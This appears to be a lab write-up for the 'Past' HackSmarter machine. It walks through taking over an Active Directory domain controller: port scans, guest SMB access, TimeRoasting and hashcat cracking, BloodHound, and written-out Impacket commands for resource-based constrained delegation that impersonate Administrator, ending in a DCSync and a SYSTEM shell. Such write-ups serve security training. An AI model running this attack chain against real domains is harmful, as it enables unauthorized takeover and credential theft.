# Past

*Lab link:* https://www.hacksmarter.org/courses/e3a8e3b6-448e-4388-9832-ae1da184293e/

## Port enumaration



Rustscan:
```bash
rustscan -a 10.0.24.13 -g -- -Pn                                         
10.0.24.13 -> [53,88,139,135,389,445,464,593,636,3268,3269,3389,5985,9389,47001,49664,49672,49668,49665,49666,49674,49675,49676,49687,49704,51337]
```

Nmap :
```bash
sudo nmap -sTCV -Pn -open -T4 10.0.24.13 -p 53,88,139,135,389,445,464,593,636,3268,3269,3389,5985,9389,47001,49668,49664,49665,49666,49674,49676,49675,49672,49687,49704
[sudo] password for kali: 
Sorry, try again.
[sudo] password for kali: 
Sorry, try again.
[sudo] password for kali: 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-31 22:27 -0400
Nmap scan report for EC2AMAZ-A5O4OL8.past.local (10.0.24.13)
Host is up (0.031s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-08-01 02:27:39Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: past.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds  Windows Server 2016 Datacenter 14393 microsoft-ds (workgroup: PAST)
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: past.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: PAST
|   NetBIOS_Domain_Name: PAST
|   NetBIOS_Computer_Name: EC2AMAZ-A5O4OL8
|   DNS_Domain_Name: past.local
|   DNS_Computer_Name: EC2AMAZ-A5O4OL8.past.local
|   DNS_Tree_Name: past.local
|   Product_Version: 10.0.14393
|_  System_Time: 2026-08-01T02:28:28+00:00
| ssl-cert: Subject: commonName=EC2AMAZ-A5O4OL8.past.local
| Not valid before: 2026-07-30T23:51:51
|_Not valid after:  2027-01-29T23:51:51
|_ssl-date: 2026-08-01T02:29:07+00:00; -1s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49672/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49674/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  msrpc         Microsoft Windows RPC
49676/tcp open  msrpc         Microsoft Windows RPC
49687/tcp open  msrpc         Microsoft Windows RPC
49704/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: EC2AMAZ-A5O4OL8; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery: 
|   OS: Windows Server 2016 Datacenter 14393 (Windows Server 2016 Datacenter 6.3)
|   Computer name: EC2AMAZ-A5O4OL8
|   NetBIOS computer name: EC2AMAZ-A5O4OL8\x00
|   Domain name: past.local
|   Forest name: past.local
|   FQDN: EC2AMAZ-A5O4OL8.past.local
|_  System time: 2026-08-01T02:28:29+00:00
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required
| smb2-time: 
|   date: 2026-08-01T02:28:32
|_  start_date: 2026-07-31T23:51:54
|_clock-skew: mean: 0s, deviation: 1s, median: 0s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
```

*observation:* Target is a DC 
## SMB enumeration 

first , lets generate host resolution using Netexec. Result will be added to our machine /etc/hosts file.
![[Pasted image 20260802145254.png]]

it appears that the user "guest" is able to read a share named "Share". 
![[Pasted image 20260802145738.png]]

and found an interesting file on it, so lets downloaded it. It contain some AD hosts name.
![[Pasted image 20260802150117.png]]

After enumerating RID with Netexec, we can note some users account and machines accounts.
![[Pasted image 20260802150413.png]]

## TimeRoasting

According to "Orange Mind-map", we can try TimeRoasting using the guest user. The attack require NTP protocol on on the target. 
![[Pasted image 20260802151148.png]]

It was a success! we got 4 hashes back.
![[Pasted image 20260802151344.png]]

## Cracking hashes

using Hashcat to crack the obtained hashes. we have to specify the hash ID and, since I'm using the raw output from Timeroast.py, the option "--username" .
```bash
hashcat -a 0 -m 31300 timeroast1.hash ~/tools/wordlist/rockyouAH9BF3.txt --username
```

One hash was cracked and it  RID correspond to the machine account name "APPDEV01$"
![[Pasted image 20260802152324.png]]
![[Pasted image 20260802152402.png]]
![[Pasted image 20260802152418.png]]

We verify is credential are valid using Netexec.
![[Pasted image 20260802152601.png]]
## Bloodhound and share enumeration using APPDEV01$

Creating Bloodhound Zip file using Netexec:

![[Pasted image 20260802152800.png]]

While enumerating shares, we can see that machine account can read new shares : NETLOGON and SYSVOL.
![[Pasted image 20260802152946.png]]

NETLOGON contain a file in which we found Tyler password.
![[Pasted image 20260802153151.png]]
![[Pasted image 20260802153204.png]]

After testing new creds, it seams that this user has some restriction:
![[Pasted image 20260802153440.png]]

The good news, he is a privileged user member of a privilege group "Server Operators" which is very interesting.
![[Pasted image 20260802154241.png]]

We can also see that he have an outbound object which is "GenericAll" over the DC.
![[Pasted image 20260802154603.png]]

## Setup  Tyler TGT

Since using the password is restricted, lets try to get a TGT and authenticate using Kerberos.

I configured realm mapping in /etc/krb5.conf file.  (I'm not sure if its required but it did helped me in other labs.)
![[Pasted image 20260802163958.png]]

Then, lets request a ticket using Impacket.
![[Pasted image 20260802164024.png]]

We have to export ticket to cache.
![[Pasted image 20260802164112.png]]

And we can confirm that ticket is valid by enumeration shares.
![[Pasted image 20260802164929.png]]
## Resource-Based Constrained Delegation

From Bloodhound, we can abuse the GenericAll using RBCD technique.

1st, we need to create a machine account using Impacket:
```bash
impacket-addcomputer  -computer-name 'hacked$' -computer-pass 'Passw0rd!' -dc-host EC2AMAZ-A5O4OL8.past.local -domain-netbios 'past.local' 'past.local'/'tyler':'<password>' -k
```
![[Pasted image 20260802165312.png]]

Then, we need to configure the delegation:
```bash
impacket-rbcd -delegate-from 'hacked$' -delegate-to 'EC2AMAZ-A5O4OL8$' -action 'write' 'past.local'/'tyler':'<password>' -k 
```
![[Pasted image 20260802165612.png]]

And finally, we request a Service Ticket (ST) pretending to be the Administrator to controlled machine:
```bash
$ unset KRB5CCNAME #unset Tyler cached ticket
$ impacket-getST -spn 'cifs/EC2AMAZ-A5O4OL8.past.local' -impersonate 'Administrator' 'past.local'/'hacked$':'Passw0rd!'
```
![[Pasted image 20260802170831.png]]

And success, we have Administrator ST.

## DCSync and compromising DC

Now lets, cache the the new ticket:
![[Pasted image 20260802171120.png]]

And dump remotely NTDS stored hashes:
![[Pasted image 20260802171334.png]]

We successfully have Administrator hash that we could use with Evil-winrm.

or instead, we could run psexecsvc.py with the same TGT where we will have NT Autority/system terminal.
![[Pasted image 20260802171631.png]]



Happy Hunting!

---
*reference:*
http://bloodhound.specterops.io/resources/edges/generic-all
https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg
https://github.com/sensepost/susinternals/blob/main/psexecsvc.py